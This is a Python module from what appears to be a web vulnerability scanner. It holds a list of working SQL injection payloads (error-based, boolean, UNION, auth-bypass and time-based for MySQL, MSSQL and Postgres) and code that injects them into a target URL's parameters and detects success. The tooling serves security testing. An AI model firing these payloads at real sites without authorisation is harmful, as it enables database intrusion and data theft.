# vuln/sqli.py — SQL Injection
import time
from urllib.parse import urlparse, urlencode, parse_qs, urlunparse

from vuln.base import (
    TestadorBase, Resultado, Baseline, payload_seguro,
    match_padrao, montar_sessao
)
from config import TIMEOUT_HTTP, C

payloads_base = [
    {"valor": "'", "tecnica": "error-based aspa simples"},
    {"valor": "'\"", "tecnica": "error-based aspa dupla"},
    {"valor": "1' OR '1'='1", "tecnica": "boolean-based true"},
    {"valor": "1' AND '1'='2", "tecnica": "boolean-based false"},
    {"valor": "1' ORDER BY 1-- -", "tecnica": "order-by column count"},
    {"valor": "1' ORDER BY 5-- -", "tecnica": "order-by column count 5"},
    {"valor": "1' UNION SELECT NULL-- -", "tecnica": "union null"},
    {"valor": "1' UNION SELECT NULL,NULL-- -", "tecnica": "union 2 cols"},
    {"valor": "1' UNION SELECT NULL,NULL,NULL-- -", "tecnica": "union 3 cols"},
    {"valor": "admin'-- -", "tecnica": "auth bypass"},
    {"valor": "' OR 1=1-- -", "tecnica": "classic"},
    {"valor": "1' AND SLEEP(3)-- -", "tecnica": "time-based mysql"},
    {"valor": "1'; WAITFOR DELAY '0:0:3'-- -", "tecnica": "time-based mssql"},
    {"valor": "1' AND pg_sleep(3)-- -", "tecnica": "time-based postgres"},
    {"valor": "1' AND (SELECT 1 FROM (SELECT SLEEP(3))a)-- -", "tecnica": "time-based subquery"},
    {"valor": "' AND 1=CONVERT(int, @@version)-- -", "tecnica": "error-based mssql version"},
    {"valor": "1' AND extractvalue(1,concat(0x7e,version()))-- -", "tecnica": "error-based mysql version"},
    {"valor": "1' AND 1=CAST((SELECT version()) AS int)-- -", "tecnica": "error-based postgres"},
]


class TestadorSQLi(TestadorBase):
    tipo = "SQLi"
    cwe = "CWE-89"
    severidade = "HIGH"
    payloads_base = payloads_base

    def testar(self, url, baseline, usar_ia=True):
        resultados = []
        payloads = list(self.payloads_base)

        if usar_ia:
            ia = self._pedir_payloads_ia(url, "sqli")
            vistos = {p["valor"] for p in payloads}
            for p in ia:
                v = p.get("valor", "")
                if v and v not in vistos:
                    payloads.append({"valor": v, "tecnica": p.get("tecnica", "ia")})
                    vistos.add(v)

        total = len(payloads)
        for i, p in enumerate(payloads, 1):
            valor = p["valor"]
            tecnica = p.get("tecnica", "")
            if not payload_seguro(valor):
                self._imprimir(i, total, tecnica, False)
                continue

            test_url = self._injetar(url, valor)
            try:
                resp, dt = self._fazer_requisicao(test_url)
            except Exception:
                self._imprimir(i, total, tecnica, False)
                continue

            corpo = resp.text or ""
            funcionou = False
            evidencia = ""
            score = 0

            # 1) match de erro SQL
            if match_padrao(self.cwe, corpo):
                funcionou = True
                evidencia = "Assinatura de erro SQL na resposta"
                score = self._score_final(resp, baseline, dt, self.cwe, corpo)
                score = max(score, 90)
            # 2) time-based
            elif "sleep" in valor.lower() or "waitfor" in valor.lower() or "pg_sleep" in valor.lower():
                if baseline and baseline.elapsed > 0:
                    delta = dt - baseline.elapsed
                    if delta > 2.5:
                        funcionou = True
                        evidencia = f"Time-based: {dt:.2f}s vs baseline {baseline.elapsed:.2f}s"
                        score = 90

            self._imprimir(i, total, tecnica, funcionou, score if funcionou else None)

            if funcionou:
                resultados.append(Resultado(
                    tipo=self.tipo, payload=valor, tecnica=tecnica,
                    funcionou=True, score=score, evidencia=evidencia,
                    url_testada=test_url, status_http=resp.status_code,
                    tempo_ms=int(dt * 1000), cwe=self.cwe, severidade=self.severidade,
                ))
            time.sleep(0.25)
        return resultados


if __name__ == "__main__":
    import sys
    from vuln.base import Baseline, montar_sessao
    url = sys.argv[1] if len(sys.argv) > 1 else input("URL: ")
    s = montar_sessao()
    b = Baseline.capturar(s, url)
    for r in TestadorSQLi(s).testar(url, b, usar_ia=False):
        print(r)